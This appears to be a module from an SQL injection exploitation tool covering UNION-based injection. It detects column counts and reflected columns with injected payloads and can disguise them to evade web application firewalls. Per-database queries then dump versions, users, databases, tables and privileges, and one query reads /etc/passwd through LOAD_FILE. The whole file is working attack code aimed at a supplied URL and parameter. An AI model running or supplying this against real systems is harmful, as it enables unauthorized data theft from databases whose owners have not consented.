"""
Technique: UNION-Based SQLi
-----------------------------
Most powerful — directly reads data in the HTTP response.

Steps:
  1. Determine number of columns (ORDER BY / NULL method)
  2. Find which column(s) are reflected in the response
  3. Inject data extraction queries into reflected columns
  4. Extract DB metadata: version, user, databases, tables, columns, data

Works for: MySQL, PostgreSQL, MSSQL, Oracle, SQLite
"""

import re
from ..core import request, compare_responses, R, G, Y, C, DIM, BOLD, RST
from ..tamper.engine import generate_variants


MAX_COLS = 20  # max columns to try

# Column count detection via ORDER BY
def _orderby_payloads(n: int) -> list:
    return [
        f"' ORDER BY {n}--",
        f"' ORDER BY {n}#",
        f"\" ORDER BY {n}--",
        f" ORDER BY {n}--",
        f"') ORDER BY {n}--",
    ]


# NULL-based UNION probes
def _union_null_payload(n: int, quote: str = "'") -> str:
    nulls = ",".join(["NULL"] * n)
    return f"{quote} UNION SELECT {nulls}--"


# UNION with marker values to detect reflection
MARKER = "Z33X1337"

def _union_marker_payload(n: int, reflect_col: int, quote: str = "'") -> str:
    cols = []
    for i in range(1, n + 1):
        if i == reflect_col:
            cols.append(f"'{MARKER}'")
        else:
            cols.append("NULL")
    return f"{quote} UNION SELECT {','.join(cols)}--"


# Full data extraction payloads per DB
UNION_QUERIES = {
    "MySQL": {
        "version":       "SELECT VERSION()",
        "database":      "SELECT DATABASE()",
        "user":          "SELECT USER()",
        "hostname":      "SELECT @@hostname",
        "datadir":       "SELECT @@datadir",
        "all_databases": "SELECT GROUP_CONCAT(schema_name SEPARATOR ',') FROM information_schema.schemata",
        "all_tables":    "SELECT GROUP_CONCAT(table_name SEPARATOR ',') FROM information_schema.tables WHERE table_schema=DATABASE()",
        "all_columns":   "SELECT GROUP_CONCAT(column_name SEPARATOR ',') FROM information_schema.columns WHERE table_schema=DATABASE() LIMIT 1",
        "user_privs":    "SELECT GROUP_CONCAT(PRIVILEGE_TYPE SEPARATOR ',') FROM information_schema.USER_PRIVILEGES",
        "file_read":     "SELECT LOAD_FILE('/etc/passwd')",
    },
    "PostgreSQL": {
        "version":       "SELECT version()",
        "database":      "SELECT current_database()",
        "user":          "SELECT current_user",
        "all_databases": "SELECT string_agg(datname,',') FROM pg_database",
        "all_tables":    "SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='public'",
        "all_columns":   "SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_schema='public' LIMIT 1",
        "superuser":     "SELECT usesuper FROM pg_user WHERE usename=current_user",
    },
    "MSSQL": {
        "version":       "SELECT @@VERSION",
        "database":      "SELECT DB_NAME()",
        "user":          "SELECT SYSTEM_USER",
        "hostname":      "SELECT HOST_NAME()",
        "all_databases": "SELECT STRING_AGG(name,',') FROM sys.databases",
        "all_tables":    "SELECT STRING_AGG(table_name,',') FROM information_schema.tables",
        "is_sysadmin":   "SELECT IS_SRVROLEMEMBER('sysadmin')",
    },
    "Oracle": {
        "version":       "SELECT banner FROM v$version WHERE ROWNUM=1",
        "database":      "SELECT global_name FROM global_name",
        "user":          "SELECT user FROM dual",
        "all_tables":    "SELECT listagg(table_name,',') WITHIN GROUP (ORDER BY table_name) FROM all_tables WHERE ROWNUM<20",
        "dba_check":     "SELECT COUNT(*) FROM session_privs WHERE PRIVILEGE='DBA'",
    },
    "SQLite": {
        "version":       "SELECT sqlite_version()",
        "all_tables":    "SELECT group_concat(tbl_name) FROM sqlite_master WHERE type='table'",
        "schema":        "SELECT group_concat(sql) FROM sqlite_master WHERE type='table'",
    },
    "generic": {
        "version":       "SELECT VERSION()",
        "database":      "SELECT DATABASE()",
        "user":          "SELECT USER()",
    },
}


def _detect_column_count(url: str, param: str, baseline: dict,
                           method: str, cookies: str, waf_name: str,
                           tamper: bool) -> int:
    """
    Detect column count using ORDER BY binary-search style.
    Returns column count or 0 if not found.
    """
    # Try ORDER BY from 1 to MAX_COLS
    last_ok = 0
    for n in range(1, MAX_COLS + 1):
        for raw_pl in _orderby_payloads(n)[:2]:
            variants = generate_variants(raw_pl, waf_name) if tamper else [("raw", raw_pl)]
            for _, payload in variants[:1]:
                if method.upper() == "GET":
                    resp = request(url, params={param: payload}, cookies=cookies)
                else:
                    resp = request(url, method=method, data={param: payload}, cookies=cookies)

                diff = compare_responses(baseline, resp)
                # If ORDER BY N causes an error but N-1 didn't → N-1 columns
                if resp["status"] in (500, 400) or resp["detected_db"] or diff["similarity"] < 0.5:
                    if last_ok > 0:
                        return last_ok
                else:
                    last_ok = n
                break

    # Fallback: NULL method
    for n in range(1, MAX_COLS + 1):
        for quote in ("'", '"', " "):
            payload = _union_null_payload(n, quote)
            variants = generate_variants(payload, waf_name) if tamper else [("raw", payload)]
            for _, final_pl in variants[:1]:
                if method.upper() == "GET":
                    resp = request(url, params={param: final_pl}, cookies=cookies)
                else:
                    resp = request(url, method=method, data={param: final_pl}, cookies=cookies)

                if resp["status"] not in (500, 400) and not resp["detected_db"]:
                    diff = compare_responses(baseline, resp)
                    if diff["similarity"] > 0.3:
                        return n

    return 0


def _find_reflected_column(url: str, param: str, col_count: int,
                             method: str, cookies: str, waf_name: str,
                             tamper: bool) -> tuple:
    """
    Find which column is reflected in the response.
    Returns (column_index, working_quote) or (0, None).
    """
    for quote in ("'", '"', " "):
        for col_idx in range(1, col_count + 1):
            payload = _union_marker_payload(col_count, col_idx, quote)
            variants = generate_variants(payload, waf_name) if tamper else [("raw", payload)]

            for _, final_pl in variants[:1]:
                if method.upper() == "GET":
                    resp = request(url, params={param: final_pl}, cookies=cookies)
                else:
                    resp = request(url, method=method, data={param: final_pl}, cookies=cookies)

                if MARKER in resp["body"]:
                    return (col_idx, quote)

    return (0, None)


def _build_union_extract(col_count: int, reflect_col: int,
                          query: str, quote: str, db: str) -> str:
    """Build UNION SELECT with extraction query in reflected column."""
    cols = []
    for i in range(1, col_count + 1):
        if i == reflect_col:
            # DB-specific null concat for Oracle
            if db == "Oracle":
                cols.append(f"({query})")
            else:
                cols.append(f"({query})")
        else:
            if db == "Oracle":
                cols.append("NULL")
            else:
                cols.append("NULL")

    union = f"{quote} UNION SELECT {','.join(cols)}--"
    return union


def run(url: str, param: str, baseline: dict,
        method: str = "GET", cookies: str = None,
        db_hint: str = None, waf_name: str = None,
        tamper: bool = False, verbose: bool = True) -> dict:

    results = {
        "technique": "union_based",
        "vulnerable": False,
        "col_count": 0,
        "reflect_col": 0,
        "db_engine": db_hint,
        "extracted_data": {},
        "requests_made": 0,
    }

    if verbose:
        print(f"\n  {C}[UNION-BASED]{RST} Detecting column count on param: {Y}{param}{RST}")

    col_count = _detect_column_count(url, param, baseline, method,
                                      cookies, waf_name, tamper)
    results["col_count"] = col_count
    results["requests_made"] += col_count * 3

    if col_count == 0:
        if verbose:
            print(f"  {DIM}[-] Union-based: could not determine column count{RST}")
        return results

    if verbose:
        print(f"  {G}[+] Column count: {col_count}{RST}")
        print(f"  {C}[*] Finding reflected column...{RST}")

    reflect_col, quote = _find_reflected_column(url, param, col_count,
                                                  method, cookies, waf_name, tamper)
    results["requests_made"] += col_count * 2

    if reflect_col == 0:
        if verbose:
            print(f"  {DIM}[-] No reflected column found — response may not show UNION output{RST}")
        return results

    results["vulnerable"] = True
    results["reflect_col"] = reflect_col

    if verbose:
        print(f"  {G}[+] Reflected column: {reflect_col} (quote: {repr(quote)}){RST}")
        print(f"\n  {R}{BOLD}[!!!] UNION-BASED CONFIRMED{RST}")
        print(f"\n  {C}[*] Extracting database information...{RST}\n")

    db = db_hint or "MySQL"
    queries = UNION_QUERIES.get(db, UNION_QUERIES["generic"])

    for data_type, query in queries.items():
        payload = _build_union_extract(col_count, reflect_col, query, quote, db)
        variants = generate_variants(payload, waf_name) if tamper else [("raw", payload)]

        for _, final_pl in variants[:2]:
            if method.upper() == "GET":
                resp = request(url, params={param: final_pl}, cookies=cookies)
            else:
                resp = request(url, method=method, data={param: final_pl}, cookies=cookies)

            results["requests_made"] += 1

            # Extract value from response
            body = resp["body"]
            # Look for our marker-adjacent data, or just search for meaningful content
            extracted = None

            # Try to find data near common response markers
            patterns = [
                rf"{MARKER}([^\s<>\"'{{}}]+)",
                r'"([a-zA-Z0-9._/@:\-]{5,100})"',
                r'>([a-zA-Z0-9._/@:\-]{5,100})<',
            ]

            for pat in patterns:
                m = re.search(pat, body)
                if m:
                    val = m.group(1).strip()
                    if len(val) > 3 and val != MARKER:
                        extracted = val
                        break

            if extracted:
                results["extracted_data"][data_type] = extracted
                if verbose:
                    print(f"  {G}[+] {data_type:<16}: {extracted}{RST}")
                break
        else:
            if verbose:
                print(f"  {DIM}[-] {data_type:<16}: (not reflected){RST}")

    return results
